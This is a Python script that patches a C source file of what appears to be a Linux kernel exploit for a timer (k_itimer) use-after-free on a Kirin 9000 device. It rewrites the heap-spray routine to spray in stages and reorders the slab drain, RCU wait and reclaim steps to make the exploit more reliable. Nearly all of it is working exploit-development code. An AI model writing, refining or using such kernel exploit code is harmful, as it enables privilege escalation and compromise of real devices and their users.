p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

# spray_pages: append instead of replacing, so we can spray in stages
s = s.replace('''static int spray_pages(uint64_t target, int npages)
{
    unsigned char *payload = malloc(PAGE);
    int done = 0;

    if (!payload)
        return 0;
    build_payload(payload, PAGE, target);

    g_spray = calloc((size_t)npages, sizeof(*g_spray));
    if (!g_spray) {
        free(payload);
        return 0;
    }
    for (int i = 0; i < npages; i++) {
        unsigned char *p = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p == MAP_FAILED)
            break;
        memcpy(p, payload, PAGE);
        g_spray[i] = p;
        done++;
    }
    g_spray_n = done;
    free(payload);
    return done;
}''',
'''#define SPRAY_MAX_SLOTS 65536
static unsigned char *g_spray_slots[SPRAY_MAX_SLOTS];

/* Appends `npages` fresh anonymous pages carrying the payload.  Called several
 * times per round: the victim slab can return to the buddy allocator at an
 * unpredictable moment (it depends on when k_itimer_rcu_free() runs relative to
 * our drain), so we keep offering pages instead of spraying once. */
static int spray_pages(uint64_t target, int npages)
{
    unsigned char *payload = malloc(PAGE);

    if (!payload)
        return 0;
    build_payload(payload, PAGE, target);

    for (int i = 0; i < npages && g_spray_n < SPRAY_MAX_SLOTS; i++) {
        unsigned char *p = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p == MAP_FAILED)
            break;
        memcpy(p, payload, PAGE);
        g_spray_slots[g_spray_n++] = p;
    }
    free(payload);
    return g_spray_n;
}''')

s = s.replace('''static unsigned char **g_spray;
static int g_spray_n;''', '''static int g_spray_n;''')
s = s.replace('''    for (int i = 0; i < g_spray_n; i++)
        munmap(g_spray[i], PAGE);
    free(g_spray);
    g_spray = NULL;
    g_spray_n = 0;''',
              '''    for (int i = 0; i < g_spray_n; i++)
        munmap(g_spray_slots[i], PAGE);
    g_spray_n = 0;''')

# staged reclaim sequence
s = s.replace('''    /* 1. let k_itimer_rcu_free() actually run (grace period + callback) */
    usleep((useconds_t)cfg->rcu_wait_ms * 1000);
    if (g_verbose)
        dump_slab("after-rcu");

    /* 2. free our prefill: the victim slab (all of whose objects came from that
     *    prefill) becomes empty and SLUB hands the order-1 page to the buddy */
    free_prefill();
    if (g_verbose)
        dump_slab("after-drain");

    /* 3. deactivate the victim slab so the empty slab is actually discarded.
     *    --norefill skips this (it costs ~50ms of extra exposure). */
    if (!cfg->norefill) {
        refill_free_on_cpu5(cfg->refill);
        churn_timers(CHURN);
        if (g_verbose)
            dump_slab("after-refill");
    }

    /* 4. reclaim it with our payload */
    int n = spray_pages(cfg->target, cfg->spray);
    logf_("round%d: sprayed %d pages\\n", idx, n);
    if (g_verbose)
        dump_slab("after-spray");
''',
'''    /* The victim slab only reaches the buddy allocator once *both* hold:
     *   - k_itimer_rcu_free() has run (call_rcu from exit_itimers/do_exit), and
     *   - every other object of that slab (our prefill) is freed.
     * The relative order of those two events is not deterministic, and SLUB
     * only discards a slab whose inuse drops to 0 *during a free*.  So: free,
     * wait, spray, wait, spray... and only then reap. */
    usleep(60000);
    free_prefill();
    if (g_verbose)
        dump_slab("after-drain");

    usleep((useconds_t)cfg->rcu_wait_ms * 1000);
    if (g_verbose)
        dump_slab("after-rcu");

    if (!cfg->norefill) {
        refill_free_on_cpu5(cfg->refill);
        churn_timers(CHURN);
        if (g_verbose)
            dump_slab("after-refill");
    }

    int n = 0;
    for (int stage = 0; stage < 3; stage++) {
        n = spray_pages(cfg->target, cfg->spray / 3);
        usleep(40000);
    }
    logf_("round%d: sprayed %d pages total\\n", idx, n);
    if (g_verbose)
        dump_slab("after-spray");
''')

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
